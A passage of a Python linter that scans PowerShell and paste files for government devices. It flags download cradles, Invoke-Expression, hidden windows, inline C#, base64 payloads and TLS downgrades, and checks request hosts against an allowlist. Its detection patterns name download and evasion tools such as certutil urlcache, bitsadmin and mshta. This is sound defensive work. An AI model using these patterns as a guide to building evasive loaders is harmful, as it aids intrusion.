    rel_path: str = "",
    is_anax_helper: bool = False,
    has_reviewer: bool = False,
    suffix: str = "",
) -> list[str]:
    """Return the AMSI finding messages for one statement of PowerShell or paste code.

    Args:
        statement: one statement (a raw line or a joined backtick-continued statement) without its comment.
        rel_path: relative path to the file being scanned.
        is_anax_helper: True when the statement is inside the Invoke-AnaxRunspace function body.
        has_reviewer: True when a SECURITY-REVIEWER / NIPR-6 reviewer comment precedes the line.
        suffix: lower-case file extension.

    Returns:
        List of finding messages (empty when the statement is clean).
    """
    msgs: list[str] = []
    txt_rev = _is_txt_reviewer_line(statement, suffix)
    if RE_CREATE_NO_WINDOW.search(statement):
        msgs.append("hidden child process (CreateNoWindow) forbidden")
    has_cmd = bool(RE_CMD_PARAM.search(statement))
    if has_cmd and RE_CHILD_PS.search(statement):
        msgs.append("child PowerShell with -Command forbidden")
    elif has_cmd and RE_HIDDEN_STYLE.search(statement) and not txt_rev:
        msgs.append("-WindowStyle Hidden with -Command forbidden")
    if RE_HIDDEN_STYLE.search(statement) and not txt_rev:
        if not _is_allowed_hidden_file_launcher(statement, has_reviewer, has_cmd, suffix):
            msgs.append("-WindowStyle Hidden requires explicit PowerShell -File launcher and SECURITY-REVIEWER comment")
    if RE_NONPUBLIC.search(statement):
        msgs.append("BindingFlags NonPublic reflection forbidden")
    if RE_INLINE_CS.search(statement) or RE_INLINE_CS_SPLAT.search(statement) or RE_DLLIMPORT.search(statement):
        msgs.append("Add-Type -MemberDefinition/-TypeDefinition / DllImport forbidden")
    if RE_ROGUE_RUNSPACE.search(statement) and not is_anax_helper:
        msgs.append("rogue runspace (RunspaceFactory/CreateRunspace/[powershell]::Create) forbidden outside Invoke-AnaxRunspace helper")
    if RE_ASSEMBLY_LOAD.search(statement):
        msgs.append("Assembly::Load forbidden")
    if RE_SPLIT_BASE64.search(statement):
        msgs.append("split/concatenated base64 in FromBase64String forbidden")
    if RE_BYPASS_LITERAL.search(statement):
        msgs.append("literal 'Bypass' token string forbidden")
    return msgs


def _check_amsi(
    rel_path: str,
    lines: list[str],
    here_lines: set[int],
    here_closers: dict[int, int] | None = None,
) -> list[str]:
    """Check PowerShell source or paste bundle for AMSI trigger patterns.

    Args:
        rel_path: relative path to the file being scanned.
        lines: full list of lines in the file.
        here_lines: line indices strictly inside here-string bodies.
        here_closers: optional map of here-string closing line index to post-delimiter offset.

    Returns:
        List of NIPR-AMSI finding strings (empty for an exempt path).
    """
    if not _amsi_in_scope(rel_path):
        return []
    findings: list[str] = []
    closers = here_closers or {}
    suffix = pathlib.PurePosixPath(rel_path).suffix.lower()
    helper_lines = _anax_runspace_lines(rel_path, lines, suffix, here_lines, closers)
    joined = _joined_lines(lines, closers)
    for idx, line in enumerate(lines):
        if is_comment_line(line, suffix, in_herestring=(idx in here_lines)):
            continue
        in_helper = idx in helper_lines
        has_rev = has_reviewer_comment_above(lines, idx, suffix=suffix)
        skip = closers.get(idx, 0)
        statement = joined[idx]
        for stmt in {line, statement} - {None}:
            code = _code_part(stmt, skip_prefix=skip)
            for msg in _amsi_statement_findings(code, rel_path, in_helper, has_rev, suffix):
                finding = f"{rel_path}:{idx + 1}: NIPR-AMSI {msg}"
                if finding not in findings:
                    findings.append(finding)
    code_body = "\n".join(
        "" if is_comment_line(ln, suffix, in_herestring=(i in here_lines)) else _code_part(ln, skip_prefix=closers.get(i, 0))
        for i, ln in enumerate(lines)
    )
    for m in RE_SPLIT_BASE64_ML.finditer(code_body):
        lineno = code_body[:m.start()].count("\n") + 1
        finding = f"{rel_path}:{lineno}: NIPR-AMSI split/concatenated base64 in FromBase64String forbidden"
        if finding not in findings:
            findings.append(finding)
    findings.extend(_check_amsi_herestrings(rel_path, lines))
    return findings


def _check_amsi_herestrings(rel_path: str, lines: list[str]) -> list[str]:
    """Flag here-strings whose body contains PowerShell code payloads.

    Args:
        rel_path: relative path to the file being scanned.
        lines: full list of lines in the file.

    Returns:
        List of NIPR-AMSI finding strings (empty when no executable here-strings found).
    """
    if not _amsi_in_scope(rel_path):
        return []
    findings: list[str] = []
    reported_starts: set[int] = set()
    pairs, _ = _iter_herestring_lines(lines)
    for idx, here_start in pairs:
        if here_start not in reported_starts and RE_PS_CODE_PAYLOAD.search(lines[idx]):
            findings.append(
                f"{rel_path}:{here_start + 1}: NIPR-AMSI PowerShell code payload inside here-string forbidden"
            )
            reported_starts.add(here_start)
    return findings


def is_comment_line(line: str, suffix: str, in_herestring: bool = False) -> bool:
    """Return True when a line outside a here-string is purely a comment.

    Args:
        line: single source line to inspect.
        suffix: lower-case file extension.
        in_herestring: True when the line lies inside a PowerShell here-string body.

    Returns:
        True if the line is blank or a pure comment outside a here-string.
    """
    if in_herestring:
        return False
    stripped = line.lstrip()
    if not stripped:
        return True
    if suffix in {".ps1", ".psm1", ".psd1", ".py", ".sh", ".yml", ".yaml", ".txt"}:
        return stripped.startswith("#")
    return False


def has_reviewer_comment_above(lines: list[str], idx: int, window: int = 8, suffix: str = "") -> bool:
    """Return True if a security-reviewer comment block appears within window lines above idx.

    Args:
        lines: list of source lines in the file.
        idx: zero-based line index of the target statement.
        window: maximum number of preceding comment lines to check.
        suffix: lower-case file extension (embedded single-quoted comments allowed only in .txt pastes).

    Returns:
        True if an authorized reviewer comment block was found, False otherwise.
    """
    start = max(0, idx - window)
    comment_lines = []
    for i in range(idx - 1, start - 1, -1):
        stripped = lines[i].strip()
        if not stripped:
            continue
        if stripped.startswith("#"):
            comment_lines.append(stripped)
        elif stripped.startswith("<#") and not re.search(r"#>\s*\S", stripped):
            comment_lines.append(stripped)
        elif suffix == ".txt" and RE_TXT_QUOTED_COMMENT.fullmatch(stripped):
            comment_lines.append(stripped[1:].lstrip())
        else:
            break
    if not comment_lines:
        return False
    block = " ".join(reversed(comment_lines))
    return bool(RE_REVIEWER_COMMENT.search(block))


def _is_test_file(rel_path: str) -> bool:
    """Return True if rel_path is under the top-level tests/ folder, the only place for negative fixtures.

    A file named like a test (test_*, *_test.py, *.tests.ps1) elsewhere, for example under scripts/gov/, is scanned:
    a name alone must not exempt a file that can reach a gov device.
    """
    return rel_path.replace("\\", "/").startswith("tests/")


def _code_part(line: str, skip_prefix: int = 0) -> str:
    """Return line without a trailing PowerShell '#' comment (a '#' outside quotes/subexpressions).

    Honors backtick escapes (`"), doubled quotes ("" / ''), $(...) nesting, and here-string closers.

    Args:
        line: one source line.
        skip_prefix: leading closing-delimiter length (e.g., '@) to blank before lexing.

    Returns:
        The text before the comment, or the whole line when it has none.
    """
    stack: list[str] = []
    pos, n = min(max(skip_prefix, 0), len(line)), len(line)
    prefix = " " * pos
    if "#" not in line:  # no comment to cut: the same result as the loop below, about 4 times faster on a large paste
        return prefix + line[skip_prefix:] if skip_prefix > 0 else line
    while pos < n:
        if not stack or stack[-1] in {"sub", "par"}:
            ch = line[pos]
            if ch == "#" and (pos == skip_prefix or line[pos - 1].isspace() or line[pos - 1] == ";"):
                return prefix + line[skip_prefix:pos]
        pos = _step_ps_char(line, pos, stack)
    return prefix + line[skip_prefix:] if skip_prefix > 0 else line


def _joined_lines(lines: list[str], here_closers: dict[int, int] | None = None) -> list[str | None]:
    """Return, for each line, the statement it starts with its backtick-continued lines joined (PowerShell).

    A backtick continues a line only when it ends the code part: a backtick at the end of a comment does not,
    because a PowerShell comment ends at the end of its line.

    Args:
        lines: list of source lines in the file.
        here_closers: optional map of here-string closing line index to post-delimiter offset.

    Returns:
        A list as long as lines: item i is line i plus each next line while its code part ends with a backtick;
        None for a line that continues the line above. scan_text scans each raw line as well, so no line is skipped.
    """
    closers = here_closers or {}
    out: list[str | None] = []
    i = 0
    while i < len(lines):
        text, j = lines[i], i
        while j + 1 < len(lines):
            code = _code_part(text, skip_prefix=closers.get(j, 0) if j == i else 0).rstrip()
            if not code.endswith("`") or not code.strip():
                break
            j += 1
            text = code[:-1] + " " + lines[j].strip()
        out.append(text)
        out.extend([None] * (j - i))
        i = j + 1
    return out


_PS_BASE64_RULES: tuple[tuple[re.Pattern[str], str], ...] = (
    (RE_BASE64_KIND, "NIPR-5 Kind = 'base64' paste embed forbidden (use Kind = 'text' and plain-text files)"),
    (RE_BASE64_ZIP_BLOB, "NIPR-5 base64-encoded ZIP/binary blob (UEsDB...) forbidden"),
    (RE_BASE64_DATA_URI, f"NIPR-5 embedded literal base64 data URI (>{BASE64_MAX_LITERAL_LEN} chars) forbidden"),
    (RE_FROMBASE64_LITERAL, f"NIPR-5 literal base64 payload (>{BASE64_MAX_LITERAL_LEN} chars) in FromBase64String forbidden"),
)


def _check_ps_invariants(
    rel_path: str, suffix: str, idx: int, line: str, lines: list[str], skip_prefix: int = 0
) -> list[str]:
    """Check PowerShell-specific NIPR invariants (2, 3, 5, 6, 7) on one line.

    Args:
        rel_path: relative path to the file being scanned.
        suffix: lower-case extension of the file.
        idx: zero-based line index.
        line: text of the line.
        lines: full list of lines in the file.
        skip_prefix: leading closing-delimiter length (e.g., '@) to blank before lexing.

    Returns:
        List of violation finding strings.
    """
    findings: list[str] = []
    lineno = idx + 1
    if suffix in {".ps1", ".psm1", ".txt"} and RE_INLINE_CS_SPLAT.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-2 inline C# compilation (Add-Type splatted TypeDefinition/MemberDefinition) forbidden")
    if RE_INLINE_CS.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-2 inline C# compilation (Add-Type/csc.exe) forbidden")
    if RE_TEMP_PS1.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-3 .ps1 execution/staging in %TEMP% forbidden")
    if RE_IEX.search(line) or RE_SB_CREATE.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-5 Invoke-Expression / [ScriptBlock]::Create / InvokeScript forbidden")
    if RE_TLS_DOWNGRADE.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-5 TLS 1.0/1.1 downgrade (-bor 3072 / Ssl3 / Tls / Tls11 / 48 / 192 / 768) forbidden")
    for pat, msg in _PS_BASE64_RULES:
        if pat.search(line):
            findings.append(f"{rel_path}:{lineno}: {msg}")
    if suffix in {".ps1", ".psm1", ".txt"} and RE_HIDDEN_OR_LNK.search(line) and not _is_txt_reviewer_line(line, suffix):
        if not has_reviewer_comment_above(lines, idx, suffix=suffix):
            findings.append(
                f"{rel_path}:{lineno}: NIPR-6 -WindowStyle Hidden or WScript.Shell .lnk "
                "requires a security-reviewer comment block directly above ('# SECURITY-REVIEWER: <reason>')"
            )
    if RE_WEBCLIENT.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-7 unbounded WebClient forbidden (use bounded HttpWebRequest/TimeoutSec)")
    if RE_DEFAULT_CREDS_TRUE.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-7 UseDefaultCredentials = $true forbidden on external targets")
    if RE_DOWNLOAD_CRADLE.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-5 download cradle (DownloadString/DownloadData) forbidden")
    findings.extend(_check_recon(rel_path, lineno, line, skip_prefix=skip_prefix))
    findings.extend(_check_rule_set(rel_path, lineno, line, "NIPR-ELEV", ELEV_RULES, skip_prefix=skip_prefix))
    findings.extend(_check_rule_set(rel_path, lineno, line, "NIPR-TAMPER", TAMPER_RULES, skip_prefix=skip_prefix))
    return findings


def _check_rule_set(
    rel_path: str, lineno: int, line: str, code: str, rules: tuple[tuple[str, re.Pattern[str]], ...], skip_prefix: int = 0
) -> list[str]:
    """Check the code part of one statement (comments and strings blanked) against a named rule set.

    Args:
        rel_path: relative path to the file being scanned.
        lineno: 1-based line number of the statement.
        line: raw or backtick-joined statement text.
        code: finding code to report, for example NIPR-ELEV.
        rules: (kind, pattern) pairs.
        skip_prefix: leading closing-delimiter length (e.g., '@) to blank before lexing.

    Returns:
        List of finding strings (empty when clean).
    """
    text = _code_part(line, skip_prefix=skip_prefix)
    hits: list[str] = []
    for kind, pattern in rules:
        for match in pattern.finditer(text):
            hits.append(f"{rel_path}:{lineno}: {code} {kind} forbidden ({match.group(0)})")
    return hits



def _check_recon(rel_path: str, lineno: int, line: str, skip_prefix: int = 0) -> list[str]:
    """Check one PowerShell or paste statement for network-reconnaissance patterns (NIPR-RECON).

    Args:
        rel_path: relative path to the file being scanned.
        lineno: 1-based line number of the statement.
        line: raw or backtick-joined statement text.
        skip_prefix: leading closing-delimiter length (e.g., '@) to blank before lexing.

    Returns:
        List of NIPR-RECON finding strings (empty when clean).
    """
    code = _code_part(line, skip_prefix=skip_prefix)
    hits: list[str] = []
    for kind, pattern in RECON_RULES:
        for match in pattern.finditer(code):
            if kind == "raw socket" and RE_LOOPBACK_LISTENER.search(code):
                continue
            hits.append(f"{rel_path}:{lineno}: NIPR-RECON {kind} forbidden ({match.group(0)})")
    return hits


def _check_base64_blocks(rel_path: str, suffix: str, lines: list[str], here_lines: set[int]) -> list[str]:
    """Check for multi-line base64 binary blocks and >256-char literals decoded via FromBase64String.

    Args:
        rel_path: relative path to the file being scanned.
        suffix: lower-case extension of the file.
        lines: full list of lines in the file.
        here_lines: line indices strictly inside here-string bodies.

    Returns:
        List of NIPR-5 violation finding strings.
    """
    findings: list[str] = []
    run_start: int | None = None
    run_lines = 0
    run_chars = 0
    has_from_b64 = False

    def _flush_run() -> None:
        """Record a NIPR-5 finding when the active multi-line base64 run exceeds the limit."""
        if run_start is not None and run_lines >= 2 and run_chars > BASE64_MAX_LITERAL_LEN:
            findings.append(
                f"{rel_path}:{run_start + 1}: NIPR-5 multi-line base64 binary data block "
                f"({run_chars} chars > {BASE64_MAX_LITERAL_LEN}) forbidden"
            )

    for idx, line in enumerate(lines):
        if is_comment_line(line, suffix, in_herestring=(idx in here_lines)):
            _flush_run()
            run_start, run_lines, run_chars = None, 0, 0
            continue
        if RE_FROMBASE64_CALL.search(line):
            has_from_b64 = True
        stripped = line.strip()
        if RE_BASE64_BLOCK_LINE.match(stripped):
            if run_start is None:
                run_start = idx
            run_lines += 1
            run_chars += len(stripped)
        else:
            _flush_run()
            run_start, run_lines, run_chars = None, 0, 0
    _flush_run()

    if has_from_b64:
        for idx, line in enumerate(lines):
            if is_comment_line(line, suffix, in_herestring=(idx in here_lines)):
                continue
            if RE_BASE64_DATA_URI.search(line) or RE_FROMBASE64_LITERAL.search(line):
                continue
            if RE_BASE64_LONG_LITERAL.search(line):
                findings.append(
                    f"{rel_path}:{idx + 1}: NIPR-5 literal base64 payload "
                    f"(>{BASE64_MAX_LITERAL_LEN} chars) in file using FromBase64String forbidden"
                )
    return findings


def _scan_herestring_end(text: str, pos: int, quote: str) -> int:
    """Advance pos past a PowerShell here-string body opened by @' or @\" until line-start '@ or \"@.

    Args:
        text: full PowerShell source text.
        pos: index immediately after the opener newline.
        quote: opening quote character ("'" or '"').

    Returns:
        Index immediately after the closing delimiter, or len(text) if unclosed.
    """
    closer = quote + "@"
    n = len(text)
    while pos < n:
        nl = text.find("\n", pos)
        if text[pos:pos + 2] == closer:
            return pos + 2
        if nl == -1:
            return n
        pos = nl + 1
    return n


def _scan_quoted_end(text: str, pos: int, quote: str) -> int:
    """Advance pos past a PowerShell single- or double-quoted string literal.

    Args:
        text: full PowerShell source text.
        pos: index of the opening quote character.
        quote: opening quote character ("'" or '"').

    Returns:
        Index immediately after the closing quote, or len(text) if unclosed.
    """
    n = len(text)
    i = pos + 1
    while i < n:
        ch = text[i]
        if quote == '"' and ch == "`" and i + 1 < n:
            i += 2
            continue
        if ch == quote:
            if i + 1 < n and text[i + 1] == quote:
                i += 2
                continue
            return i + 1
        i += 1
    return n


# The characters before a "#" that starts a comment. PowerShell also starts one after an operator, but only where it reads
# an expression ("$a=# note"), not inside a command argument ("a=#b"). No short rule tells the two apart, so the FIPS and
# HOST rules read a file both ways and report what either way finds.
COMMENT_STARTS = " \t\r\n;"
COMMENT_STARTS_WIDE = COMMENT_STARTS + "(){}[],|&=+-*/%!<>:'\""


def _strip_ps_block_comments(text: str, starts: str = COMMENT_STARTS) -> str:
    """Strip PowerShell <# ... #> block comments outside quoted strings, here-strings, and # comments.

    Preserves exact line numbers by replacing each stripped block comment with its newline count (or a space
    for a single-line block comment).

    Args:
        text: raw PowerShell source text.
        starts: the characters after which a "#" starts a line comment (COMMENT_STARTS or COMMENT_STARTS_WIDE).

    Returns:
        Text with only real PowerShell <# ... #> block comments blanked out.
    """
    out: list[str] = []
    i, n = 0, len(text)
    while i < n:
        ch = text[i]
        if ch == "@" and i + 1 < n and text[i + 1] in {"'", '"'}:
            q = text[i + 1]
            j = i + 2
            while j < n and text[j] in {" ", "\t", "\r"}:
                j += 1
            if j < n and text[j] == "\n":
                end = _scan_herestring_end(text, j + 1, q)
                out.append(text[i:end])
                i = end
                continue
        if ch in {"'", '"'}:
            end = _scan_quoted_end(text, i, ch)
            out.append(text[i:end])
            i = end
            continue
        if ch == "#" and (i == 0 or text[i - 1] in starts):
            nl = text.find("\n", i)
            end = n if nl == -1 else nl + 1
            out.append(text[i:end])
            i = end
            continue
        if ch == "<" and i + 1 < n and text[i + 1] == "#":
            close = text.find("#>", i + 2)
            end = n if close == -1 else close + 2
            newlines = text[i:end].count("\n")
            out.append("\n" * newlines if newlines else " ")
            i = end
            continue
        out.append(ch)
        i += 1
    return "".join(out)


@functools.lru_cache(maxsize=2)   # the FIPS and the HOST rule read the same file
def _comment_readings(text: str, suffix: str) -> list[list[str]]:
    """Return the lines of text with block comments blanked, once for each way to read a "#" (COMMENT_STARTS_WIDE).

    Args:
        text: raw file text.
        suffix: lower-case file extension.

    Returns:
        One or two lists of lines.
    """
    first = _prepare_fips_lines(text, suffix)
    second = _prepare_fips_lines(text, suffix, COMMENT_STARTS_WIDE) if "<#" in text else first
    return [first] if first == second else [first, second]


def _prepare_fips_lines(text: str, suffix: str, starts: str = COMMENT_STARTS) -> list[str]:
    """Strip real <# ... #> block comments while keeping .txt embedded runs isolated from outer lines.

    Args:
        text: raw file text.
        suffix: lower-case file extension.
        starts: the characters after which a "#" starts a line comment.

    Returns:
        List of lines with real PowerShell block comments stripped and original 1:1 line numbering preserved.
    """
    if suffix != ".txt":
        return _strip_ps_block_comments(text, starts).splitlines()
    raw_lines = text.splitlines()
    result = [""] * len(raw_lines)
    i, n = 0, len(raw_lines)
    while i < n:
        is_emb = bool(RE_TXT_EMBEDDED_LINE.fullmatch(raw_lines[i].strip()))
        start, chunk = i, []
        while i < n:
            m = RE_TXT_EMBEDDED_LINE.fullmatch(raw_lines[i].strip())
            if bool(m) != is_emb:
                break
            chunk.append(m.group(1).replace("''", "'") if m else raw_lines[i])
            i += 1
        cleaned = _strip_ps_block_comments("\n".join(chunk), starts).splitlines()
        cleaned.extend([""] * (len(chunk) - len(cleaned)))
        result[start:i] = cleaned[: i - start]
    return result


def _check_fips(
    rel_path: str,
    text: str,
    here_lines: set[int],
    here_closers: dict[int, int],
) -> list[str]:
    """Flag explicit FIPS-unsafe .NET *Managed crypto classes in PowerShell sources and pastes outside tests/.

    Args:
        rel_path: relative path to the file being scanned.
        text: raw file text.
        here_lines: line indices strictly inside PowerShell here-string bodies.
        here_closers: map of here-string closing line index to post-delimiter offset.

    Returns:
        List of NIPR-FIPS finding strings (empty when clean or exempt).
    """
    if not _amsi_in_scope(rel_path):
        return []
    suffix = pathlib.PurePosixPath(rel_path).suffix.lower()
    findings: list[str] = []
    for idx, line in ((i, ln) for reading in _comment_readings(text, suffix) for i, ln in enumerate(reading)):
        in_here = idx in here_lines
        if is_comment_line(line, suffix, in_herestring=in_here):
            continue
        code = _code_part(line, skip_prefix=0 if suffix == ".txt" else here_closers.get(idx, 0))
        for match in RE_FIPS_MANAGED.finditer(code):
            finding = (
                f"{rel_path}:{idx + 1}: NIPR-FIPS FIPS-unsafe class forbidden "
                f"({match.group(0)}; use ::Create() or *CryptoServiceProvider)"
            )
            if finding not in findings:
                findings.append(finding)
    return findings


# ---- NIPR-HOST (AGENTS.md hard rule 2 "Hosts") ----
# The only hosts that gov-device code may name in a request: DoD365 and the app's own window. A new host is wider access:
# the Administrator approves it, and it is added here, never in a setting.
ALLOWED_HOSTS = re.compile(
    r"(?i)(?:localhost|127\.0\.0\.1|(?:[\w-]+\.)*dps\.mil|dod\.teams\.microsoft\.us|(?:[\w-]+\.)*appsplatform\.us"
    r"|(?:[\w-]+\.)*logic\.azure\.us|login\.microsoftonline\.us|(?:dod-)?graph\.microsoft\.us)"
)
RE_CMD_COMMENT = re.compile(r"(?i)^\s*@?(?:rem\b|::)")
_JOIN = r"['\"]\s*\+\s*['\"]"   # 'a' + "b"
RE_STRING_JOIN = re.compile(r"'\s*\+\s*'|\"\s*\+\s*\"|`\s*\+\s*`")
_AUTHORITY = rf"(?:{_JOIN})?([^/\\\s'\"`),;?#|]*)"
RE_URL = re.compile(rf"(?i)\b(?:https?|wss?|ftp):(?:\\?[/\\]){{2}}{_AUTHORITY}")
RE_URL_NO_SCHEME = re.compile(rf"(?<=['\"`(=])\s*//{_AUTHORITY}")
RE_VARIABLE_PART = re.compile(r"\$\{[^}]*\}|\$\([^)]*\)?|\$[\w:]+|\{[^}]*\}|<[^>]*>|%\w+%|\*|\[[^\]]*\]")
# PowerShell: the whole statement around one of these is a request.
RE_PS_REQUEST = re.compile(
    r"(?i)\bInvoke-(?:WebRequest|RestMethod)\b|(?<![\w$./\\-])(?:iwr|irm|curl(?:\.exe)?|wget(?:\.exe)?)(?=\s)"
    r"|WebRequest\]?\s*::\s*Create|\bHttpClient\b|\bWebClient\b|\bClientWebSocket\b|\bStart-BitsTransfer\b|\bbitsadmin\b"
    r"|\.\s*(?:DownloadFile|UploadString|UploadFile|UploadData|OpenRead|OpenWrite)(?:Async|TaskAsync)?\s*\("
    r"|\.\s*(?:Get|Post|Put|Delete|Patch|Send|Connect)(?:String|Stream|ByteArray)?Async\s*\(|\bBaseAddress\s*="
    r"|\bInvoke-PnP(?:SPRest|Graph)\w*|\bConnect-PnPOnline\b|\bNew-WebServiceProxy\b|\bcertutil\b[^\n]*urlcache"
)
RE_CMD_REQUEST = re.compile(r"(?i)\b(?:curl|wget|bitsadmin|certutil|ftp|tftp|powershell|pwsh|mshta)\b")
# A web command with a host and no scheme: "irm example/x" style.
RE_BARE_HOST = re.compile(
    r"(?i)(?:\bInvoke-(?:WebRequest|RestMethod)|(?<![\w$./\\-])(?:iwr|irm|curl(?:\.exe)?|wget(?:\.exe)?))\s+(?:-Ur[il]\s+)?"
    r"['\"]?((?:[\w-]+\.)+[a-z]{2,})(?=[/\s:'\"]|$)"
)
# JavaScript: the arguments of one of these calls are a request; the value of one of these properties too.
RE_JS_CALL = re.compile(
    r"\bfetch\s*\(|\bnew\s+(?:WebSocket|EventSource|Worker|SharedWorker|Request)\s*\(|\bsendBeacon\s*\(|\bimportScripts\s*\("
    r"|\bimport\s*\(|\.\s*[oO]pen\s*\(\s*(?=['\"](?i:GET|POST|PUT|DELETE|PATCH|HEAD|OPTIONS)['\"])"
    r"|\.\s*setAttribute\s*\(\s*(?=['\"](?i:src|srcset|action|data|poster)['\"])|\baxios(?:\.\w+)?\s*\("
    r"|\$\.(?:ajax|get|post|getJSON|getScript)\s*\("
)
RE_JS_SET = re.compile(r"\.\s*(?:src|srcset|action|poster)\s*=(?!=)")
# What a page loads by itself.
RE_TAG_LOAD = re.compile(
    r"(?i)<(?:script|img|image|iframe|frame|embed|source|video|audio|object|track|input|use|portal)\b[^>]*?"
    r"\b(?:src|data|srcset|poster|href)\s*=\s*([^>]*)"
    r"|<link\b(?![^>]*\brel\s*=\s*['\"]?canonical\b)[^>]*?\bhref\s*=\s*([^>]*)|<(?:form|button|input)\b[^>]*?\b(?:form)?action\s*=\s*([^>]*)"
    r"|<base\b[^>]*?\bhref\s*=\s*([^>]*)|<meta\b[^>]*\bhttp-equiv\s*=\s*['\"]?refresh\b([^>]*)"
)
RE_CSS_LOAD = re.compile(r"(?i)\burl\s*\(\s*([^)]*)|@import\s+([^;\n]*)|\bimport\s+(?:[^;'\"()]*\bfrom\s*)?(['\"][^'\"\n]*)")
# An assignment: a PowerShell variable, a declared JavaScript name, or a plain JavaScript name or property.
RE_ASSIGN = re.compile(
    r"(?i)(?P<ps>\$(?:[a-z]+:)?\w+(?:\.\w+)*)\s*\+?=(?!=)|\b(?:const|let|var)\s+(?P<js>[\w$]+)\s*=(?!=)"
    r"|(?<![\w$.\-'\"])(?P<js2>[a-z_][\w$]*(?:\.\w+)*)\s*\+?=(?![=>])"
)
RE_CMD_SET = re.compile(r"(?i)^\s*@?set\s+(?:/\w\s+)?\"?(\w+)\s*=(.*)$")
RE_XML_NAMESPACE = re.compile(r"(?i)\bxmlns(?::\w+)?\s*(?:=|%3D)\s*(?:\\?['\"]|%27|%22){1,2}(?:https?|urn):[^'\"%\s>]*")
RE_STRING = re.compile(r"'[^'\n]*'|\"[^\"\n]*\"|`[^`]*`")
RE_FUNCTION = re.compile(r"(?i)\bfunction\b[^{};]*\{|=>\s*\{")
RE_PARAM_LIST = re.compile(r"(?i)\s*(?:\[CmdletBinding\([^)]*\)\]\s*)?param\s*\(")
# What a request carries but does not reach: the text of a PowerShell -Body, and the attributes of a tag that load nothing.
RE_PS_BODY = re.compile(r"(?i)(?<=\s)-Body\s+(?=\S)")
RE_TEXT_ATTRIBUTE = re.compile(r"(?i)(?<=\s)(?:placeholder|title|alt|value|aria-label|aria-description)\s*=\s*(\"[^\"]*\"|'[^']*')")


def _outside_hosts(text: str) -> list[str]:
    """Return the literal hosts in text that ALLOWED_HOSTS does not hold (a host known only at run time is left out).

    Args:
        text: one statement, argument list or attribute value.

    Returns:
        List of hosts as the code writes them.
    """
    out = []
    for m in [*RE_URL.finditer(text), *RE_URL_NO_SCHEME.finditer(text)]:
        raw = m.group(1)
        host = re.sub(r":(?:\d|x)*$", "", RE_VARIABLE_PART.sub("x", raw))
        if not host or ALLOWED_HOSTS.fullmatch(host) or (host != raw and "." not in host):
            continue
        out.append(raw)
    return out


def _span_end(text: str, pos: int, limit: int = 6000, args: bool = False) -> int:
    """Return where the statement or argument list that starts at pos ends.

    It ends at a line end or ";" outside brackets and quotes, or at the bracket that closes the one before pos. A line that
    ends with a backtick, "|", "," or an operator goes on.

    Args:
        text: the file's text without comments.
        pos: the first character.
        limit: the most characters to read.
        args: True when pos is inside a call's parentheses, where a line end or ";" does not end it.

    Returns:
        Index of the first character after it.
    """
    depth, quote, i, end = 0, "", pos, min(len(text), pos + limit)
    while i < end:
        ch = text[i]
        if quote:
            if ch == quote or (ch == "\n" and quote != "`"):
                quote = ""
        elif ch in "'\"":
            quote = ch
        elif ch in "([{":
            depth += 1
        elif ch in ")]}":
            depth -= 1
            if depth < 0:
                return i
        elif depth == 0 and not args and (ch == ";" or (ch == "\n" and not re.search(r"[`|,+=(\\^]\s*$", text[max(pos, i - 80):i]))):
            return i
        i += 1
    return end


def _function_spans(text: str) -> list[tuple[int, int, str]]:
    """Return the (start, end, parameter names) of each function body in text, nested ones too.

    Args:
        text: the file's text without comments.

    Returns:
        List of (start, end, names) tuples.
    """
    ends = [(m, _span_end(text, m.end(), limit=len(text), args=True)) for m in RE_FUNCTION.finditer(text)]
    return [(m.end(), end, _parameters(text, m, end)) for m, end in ends]


def _parameters(text: str, m: re.Match[str], end: int) -> str:
    """Return the parameter names of a function, in lower case, with a space around each; a name with a default value is left out.

    Args:
        text: the file's text without comments.
        m: the match of RE_FUNCTION.
        end: the end of the function body.

    Returns:
        " $a b " or " ".
    """
    head = m.group(0)
    if head.startswith("="):  # an arrow function: its parameters come before "=>"
        before = re.search(r"(?:\(([^()]*)\)|([\w$]+))\s*$", text[max(0, m.start() - 300):m.start()])
        head = (before.group(1) or before.group(2) or "") if before else ""
    else:
        head = head.partition("(")[2].rpartition(")")[0]
    block = RE_PARAM_LIST.match(text, m.end(), end)
    if block:
        head += "," + text[block.end():_span_end(text, block.end(), args=True)]
    names = [re.sub(r"\[[^\]]*\]", "", p).strip().lower() for p in head.split(",")]
    return " " + "".join(n + " " for n in names if re.fullmatch(r"\$?[\w$]+", n))


def _own_parameter(name: str, low: int, pos: int, spans: list[tuple[int, int, str]]) -> bool:
    """Return True when pos is in a function with a parameter of this name, and the assignment is outside that function.

    Args:
        name: the variable's name, in lower case.
        low: where the scope of its assignment starts.
        pos: the position of the request.
        spans: the rows of _function_spans.

    Returns:
        True or False.
    """
    return any(start <= pos <= end and low < start and f" {name} " in params for start, end, params in spans)


def _without_body(request: str) -> str:
    """Return a PowerShell request without the value of -Body: a link in the text that it sends is no host that it reaches.

    Args:
        request: the statement.

    Returns:
        The statement without that value.
    """
    m = RE_PS_BODY.search(request)
    if not m:
        return request
    pos = m.end()
    if request[pos] in "'\"":
        end = _scan_quoted_end(request, pos, request[pos])
    elif re.match(r"[$@]?[({]", request[pos:]):
        start = re.compile(r"[({]").search(request, pos).end()
        end = _span_end(request, start, args=True) + 1
    else:
        end = re.compile(r"\s|$").search(request, pos).start()
    return request[:m.start()] + request[end:]


def _names_used(request: str, names: list[tuple[str, int, int, str]], pos: int,
                spans: list[tuple[int, int, str]]) -> list[str]:
    """Return the outside hosts of the variables that a request uses.

    A PowerShell variable counts inside a string too; a JavaScript name only outside strings, or in "${...}".

    Args:
        request: the request's text.
        names: the rows of _host_names.
        pos: the position of the request in the file.
        spans: the rows of _function_spans.

    Returns:
        List of hosts, one for each variable used.
    """
    code = RE_STRING.sub(lambda m: " " + " ".join(re.findall(r"\$\{([^}]*)\}", m.group(0))) + " ", request)
    out = []
    for name, low, high, host in names:
        if not low <= pos <= high or _own_parameter(name, low, pos, spans):
            continue
        ps = name.startswith("$")
        pattern = r"(?i)(?<![\w$.\-])" + (r"[$@]\{?(?:\w+:)?" if ps else "") + re.escape(name.lstrip("$")) + r"(?![\w$-])"
        if re.search(pattern, request if ps else code):
